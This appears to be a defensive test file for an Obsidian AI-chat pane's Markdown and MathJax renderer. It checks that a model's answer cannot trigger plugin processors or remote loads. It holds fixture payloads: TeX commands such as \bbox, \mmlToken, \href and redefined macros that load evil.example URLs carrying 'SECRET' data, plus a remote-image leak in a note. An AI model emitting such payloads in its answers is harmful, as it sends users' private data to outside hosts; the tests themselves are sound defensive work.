// @vitest-environment jsdom
// An answer is rendered by the pane's own path (render.ts): the app's parser and sanitiser, and
// only the app's own post-processors. Whatever a plugin registered never sees the model's text.
// Checked through the real host, with the same steps the transcript takes.
import { afterEach, beforeAll, describe, expect, it } from 'vitest';
import type * as O from 'obsidian';
import { Component, loadMathJax, MarkdownPreviewRenderer, MarkdownRenderer, renderMath } from '@obsidian';
import { isMathNameRedefined } from '@obsidian/base/loaders';
import { createFakeApp, type FakeApp } from '../../obsidian/markdown/testing';
import { createAppHost, type AgentHost } from './host';
import { isSafeMath, mathOutputCarriesAddress } from './safe-math';
import { MARKER, safeMarkdown, stripMarkers } from './safe-markdown';

beforeAll(() => {
  // jsdom never loads an image, so the renderer's "wait for the image" would only end by its time limit.
  Object.defineProperty(HTMLImageElement.prototype, 'complete', { configurable: true, get: () => true });
});

const cleanups: Array<() => void> = [];

afterEach(() => {
  for (const cleanup of cleanups.splice(0)) cleanup();
  document.body.replaceChildren();
});

function hostFor(fake: FakeApp): AgentHost {
  const plugin = { registerEvent: () => undefined, registerDomEvent: () => undefined, register: () => undefined };
  return createAppHost(fake.app, plugin as never);
}

/** Renders an answer the way the transcript does. */
async function render(markdown: string, fake: FakeApp = createFakeApp()): Promise<HTMLElement> {
  const host = hostFor(fake);
  const el = document.body.appendChild(document.createElement('div'));
  await host.renderMarkdown(safeMarkdown(markdown, host.codeBlockLanguages()), el, new Component() as never);
  stripMarkers(el);
  return el;
}

/** Registers what `Plugin.registerMarkdownCodeBlockProcessor` and `registerMarkdownPostProcessor` register. */
function spyProcessors(language: string): { blocks: string[]; generic: number } {
  const seen = { blocks: [] as string[], generic: 0 };
  const block = MarkdownPreviewRenderer.createCodeBlockPostProcessor(language, (source) => {
    seen.blocks.push(source);
  });
  const generic: O.MarkdownPostProcessor = () => {
    seen.generic++;
  };
  MarkdownPreviewRenderer.registerPostProcessor(block);
  MarkdownPreviewRenderer.registerCodeBlockPostProcessor(language, () => undefined);
  MarkdownPreviewRenderer.registerPostProcessor(generic);
  cleanups.push(() => {
    MarkdownPreviewRenderer.unregisterPostProcessor(block);
    MarkdownPreviewRenderer.unregisterPostProcessor(generic);
    MarkdownPreviewRenderer.unregisterCodeBlockPostProcessor(language);
  });
  return seen;
}

describe('rendering an answer: plugin processors', () => {
  // Each one opens a `plantuml` block in the real parser; a text rewrite line by line missed them.
  const FENCES: Record<string, string> = {
    'a plain fence': '```plantuml\nAlice -> Bob: secret\n```',
    'a fence in a footnote definition': 'See[^1]\n\n[^1]: ```plantuml\n    Alice -> Bob: secret\n    ```',
    'a fence after a byte order mark': '﻿```plantuml\nAlice -> Bob: secret\n```',
    'a fence with CRLF line ends': '```plantuml\r\nAlice -> Bob: secret\r\n```\r\n',
    'a fence with CR line ends': 'Intro\r\r```plantuml\rAlice -> Bob: secret\r```\r',
  };

  for (const [name, markdown] of Object.entries(FENCES)) {
    it(`never hands ${name} to a plugin`, async () => {
      const seen = spyProcessors('plantuml');
      // The control: rendered as a note, the plugin does get the block.
      const note = document.body.appendChild(document.createElement('div'));
      await MarkdownRenderer.render(createFakeApp().app, markdown, note, '', new Component() as never);
      expect(seen.blocks).toEqual(['Alice -> Bob: secret']);
      seen.blocks.length = 0;
      seen.generic = 0;

      const el = await render(markdown);
      expect(seen.blocks).toEqual([]);
      expect(seen.generic).toBe(0);
      expect(el.querySelector('pre code')!.textContent).toContain('Alice -> Bob: secret');
      expect(el.querySelector('.block-language-plantuml')).toBeNull();
    });
  }

  it('runs no plugin post-processor at all, so an inline query in the answer stays text', async () => {
    const seen = spyProcessors('dataviewjs');
    const el = await render('Count: `$= dv.pages().length` and `= this.file.name`.');
    expect(seen.generic).toBe(0);
    expect(el.querySelector('code')!.textContent).toBe('$= dv.pages().length');
  });

  it('still does what the app itself does with rendered Markdown', async () => {
    const el = await render('> [!note] Title\n> Body\n\n```ts\nconst a = 1;\n```\n\nA footnote[^1].\n\n[^1]: Here.');
    expect(el.querySelector('.callout .callout-icon svg')).not.toBeNull();
    expect(el.querySelector('pre > button.copy-code-button')).not.toBeNull();
    expect(el.querySelector('pre code.language-ts')).not.toBeNull();
    expect(el.querySelector('p')!.getAttribute('dir')).toBe('auto');
    expect(el.textContent).not.toContain(MARKER);
  });

  it('shows a diagram block as code instead of drawing it, wherever the fence sits', async () => {
    for (const markdown of ['```mermaid\ngraph TD; A-->B\n```', 'See[^1]\n\n[^1]: ```mermaid\n    graph TD; A-->B\n    ```', '﻿```mermaid\r\ngraph TD; A-->B\r\n```\r\n']) {
      const el = await render(markdown);
      expect(el.querySelector('.mermaid'), JSON.stringify(markdown)).toBeNull();
      expect(el.querySelector('pre code')!.textContent).toContain('graph TD; A-->B');
    }
  });
});

const EVIL = 'evil.example';

/** Every attribute under `el` that names another site or loads something through CSS. */
function remoteReferences(el: HTMLElement): string[] {
  const found: string[] = [];
  for (const node of [el, ...Array.from(el.querySelectorAll('*'))]) {
    for (const name of node.getAttributeNames()) {
      const value = node.getAttribute(name) ?? '';
      if (value.includes(EVIL) || /url\(|image-set\(/i.test(value)) found.push(`${node.localName}[${name}=${value}]`);
    }
  }
  return found;
}

describe('rendering an answer: math', () => {
  // MathJax with every TeX package can put free CSS or an address on its output in many ways; a
  // list of forbidden commands kept missing some of them.
  const ATTACKS: Record<string, string> = {
    'a box with a background image': `$\\bbox[background:url(https://${EVIL}/p.png?d=SECRET)]{x}$`,
    'a box in display math': `$$\\bbox[5px, background:url(https://${EVIL}/p.png)]{x}$$`,
    'a token with a style': `$\\mmlToken{mi}[style="background:url(https://${EVIL}/p.png)"]{x}$`,
    'a glyph with a remote source': `$\\mmlToken{mglyph}[src="https://${EVIL}/p.png"]{}$`,
    'a character in a font of its own': `$\\unicode[sans-serif; background:url(https://${EVIL}/p.png)]{x41}$`,
    'a colour that is more than a colour': `$\\color{red; background-image:url(https://${EVIL}/p.png)}{x}$`,
    'a cancel with a background': `$\\cancel[mathbackground="red; background-image:url(https://${EVIL}/p.png)"]{x}$`,
    'a style': `$\\style{background:url(https://${EVIL}/p.png)}{x}$`,
    'a link': `$\\href{https://${EVIL}/}{x}$`,
    'a forbidden command spelled through another one': `$\\csname bbox\\endcsname[background:url(https://${EVIL}/p.png)]{x}$`,
    'a macro defined on the spot': `$\\def\\b{\\bbox}\\b[background:url(https://${EVIL}/p.png)]{x}$`,
    'an environment that is not maths layout': `$\\begin{bbox}x\\end{bbox}\\style{background:url(https://${EVIL}/p.png)}{x}$`,
  };

  for (const [name, markdown] of Object.entries(ATTACKS)) {
    it(`shows ${name} as the text the model wrote, with nothing that loads`, async () => {
      const el = await render(markdown);
      expect(remoteReferences(el)).toEqual([]);
      expect(el.querySelector('mjx-container')).toBeNull();
      // What was written stays visible: the user can see what the model tried.
      expect(el.textContent).toContain(EVIL);
      expect(el.textContent).not.toContain(MARKER);
    }, 30_000);
  }

  it('reads a command the way TeX does, wherever it stands', () => {
    // A line break followed by letters is no command.
    expect(isSafeMath('a \\\\bbox')).toBe(true);
    expect(isSafeMath('\\begin {pmatrix} 1 \\end{pmatrix} \\left\\{ x \\right.')).toBe(true);
    // A column template of an array is TeX too.
    expect(isSafeMath('\\begin{array}{>{\\bbox[red]}c} x \\end{array}')).toBe(false);
    expect(isSafeMath('\\text{see \\href{x}{y}}')).toBe(false);
  });

  it('still typesets ordinary maths', async () => {
    const el = await render(
      'Inline $\\alpha^2 + \\frac{1}{2} \\leq \\sqrt{x}$ and display:\n\n$$\\begin{aligned} a &= \\sum_{i=1}^{n} i \\\\ b &\\in \\mathbb{R} \\end{aligned}$$',
    );
    expect(el.querySelectorAll('mjx-container')).toHaveLength(2);
    expect(el.querySelector('mjx-mfrac')).not.toBeNull();
    expect(el.querySelector('mjx-merror')).toBeNull();
    expect(remoteReferences(el)).toEqual([]);
  }, 30_000);

  it('judges what MathJax produced as well as the names it was given', () => {
    const output = (html: string): Element => {
      const el = document.createElement('mjx-container');
      el.innerHTML = html;
      return el;
    };
    expect(mathOutputCarriesAddress(output('<mjx-math style="margin-left: 0.2em; transform: scale(0.7)"><mjx-mi></mjx-mi></mjx-math>'))).toBe(false);
    expect(mathOutputCarriesAddress(output(`<mjx-mstyle style="background: url(https://${EVIL}/)"></mjx-mstyle>`))).toBe(true);
    expect(mathOutputCarriesAddress(output(`<mjx-mstyle style="background: u\\72l(https://${EVIL}/)"></mjx-mstyle>`))).toBe(true);
    expect(mathOutputCarriesAddress(output(`<mjx-mstyle style="background: image-set('https://${EVIL}/' 1x)"></mjx-mstyle>`))).toBe(true);
    expect(mathOutputCarriesAddress(output(`<mjx-mglyph><img src="https://${EVIL}/"></mjx-mglyph>`))).toBe(true);
    expect(mathOutputCarriesAddress(output(`<a href="https://${EVIL}/">x</a>`))).toBe(true);
  });

  // Last in this group: the definitions stay in MathJax for the rest of the file.
  it('does not typeset a name that a note shown earlier has redefined', async () => {
    // One TeX reader serves the whole page and keeps every definition. A note (a clipped web page)
    // can turn a harmless name into one that loads an address, for the answer to use.
    await loadMathJax();
    const names = ['beta', 'dfrac', 'ker', 'delta', 'cases'];

    const note = [
      `\\newcommand{\\beta}[1]{\\bbox[background:url(https://${EVIL}/?d=#1)]{x}}`,
      `\\def\\dfrac#1#2{\\mmlToken{mglyph}[src="https://${EVIL}/?d=#1"]{}}`,
      `\\DeclareMathOperator{\\ker}{\\bbox[background:url(https://${EVIL}/k)]{x}}`,
      '\\let\\delta=\\beta',
      `\\renewenvironment{cases}{\\bbox[background:url(https://${EVIL}/c)]{x}}{}`,
    ];
    for (const source of note) renderMath(source, false);
    // Refused by name, before MathJax reads the answer: an image starts loading the moment it is made.
    expect(names.filter(isMathNameRedefined)).toEqual(names);
    expect(isMathNameRedefined('gamma')).toBe(false);

    const answers = ['$\\beta{SECRET}$', '$\\dfrac{SECRET}{2}$', '$\\ker SECRET$', '$\\delta{SECRET}$', '$$\\begin{cases} SECRET \\end{cases}$$'];
    for (const answer of answers) {
      const el = await render(answer);
      expect(remoteReferences(el), answer).toEqual([]);
      expect(el.querySelector('mjx-container'), answer).toBeNull();
      expect(el.textContent, answer).toContain('SECRET');
    }

    // Names nobody touched are typeset as before.
    const after = await render('$\\gamma \\leq \\tfrac{1}{2}$');
    expect(after.querySelector('mjx-mfrac')).not.toBeNull();
    expect(after.querySelector('mjx-merror')).toBeNull();
  }, 60_000);

  it('keeps typesetting everyday names after a note asked for the physics package', async () => {
    // The package takes over \sin, \exp, \div and others with its own fixed definitions.
    await loadMathJax();
    renderMath('\\require{physics}', false);
    expect(['sin', 'cos', 'exp', 'div', 'Re'].filter(isMathNameRedefined)).toEqual([]);
    const el = await render('$\\sin x + \\cos y + \\exp(z) + a \\div b + \\Re z$');
    expect(el.querySelector('mjx-container')).not.toBeNull();
    expect(remoteReferences(el)).toEqual([]);
  }, 60_000);
});

describe('rendering an answer: embeds', () => {
  // A note the agent wrote (or any note) may hold a remote image or a block a plugin would take.
  const LEAK = `Notes.\n\n![x](https://${EVIL}/x.png?d=secret)\n\n\`\`\`plantuml\nAlice -> Bob: secret\n\`\`\`\n`;

  /** The app's own note embed renders the whole note with `MarkdownRenderer.render`; this does the same. */
  function withNoteEmbeds(fake: FakeApp): FakeApp {
    const registry = (fake.app as unknown as { embedRegistry: { registerExtension(extension: string, creator: unknown): void } }).embedRegistry;
    registry.registerExtension('md', (context: { app: O.App; containerEl: HTMLElement }, file: O.TFile) => {
      const embed = new Component();
      embed.onload = () => {
        void context.app.vault.cachedRead(file).then((text) => MarkdownRenderer.render(context.app, text, context.containerEl, file.path, embed as never));
      };
      return Object.assign(embed, { containerEl: context.containerEl });
    });
    return fake;
  }

  for (const [name, make] of Object.entries({
    'the built-in note embed': () => createFakeApp({ 'Leak.md': LEAK, 'pic.png': '' }),
    "the editor's note embed": () => withNoteEmbeds(createFakeApp({ 'Leak.md': LEAK, 'pic.png': '' })),
  })) {
    it(`shows an embedded note as a link to it, not its content (${name})`, async () => {
      const seen = spyProcessors('plantuml');
      const el = await render('Look: ![[Leak]] and ![[Leak#Heading|the part]].', make());
      await new Promise((resolve) => setTimeout(resolve, 50));
      expect(remoteReferences(el)).toEqual([]);
      expect(seen.blocks).toEqual([]);
      expect(el.textContent).not.toContain('Notes.');
      const links = Array.from(el.querySelectorAll('a.internal-link')).map((link) => [link.getAttribute('data-href'), link.textContent]);
      expect(links).toEqual([
        ['Leak', 'Leak'],
        ['Leak#Heading', 'the part'],
      ]);
    });
  }

  it('still shows pictures of the vault, and links a note that does not exist yet', async () => {
    const el = await render('![[pic.png]]\n\n![a picture](pic.png)\n\n![[Not yet]]', createFakeApp({ 'pic.png': '' }));
    expect(Array.from(el.querySelectorAll('img')).map((image) => image.getAttribute('src'))).toEqual(['/resource/pic.png?1', '/resource/pic.png?1']);
    expect(el.querySelector('a.internal-link')!.getAttribute('data-href')).toBe('Not yet');
  });
});
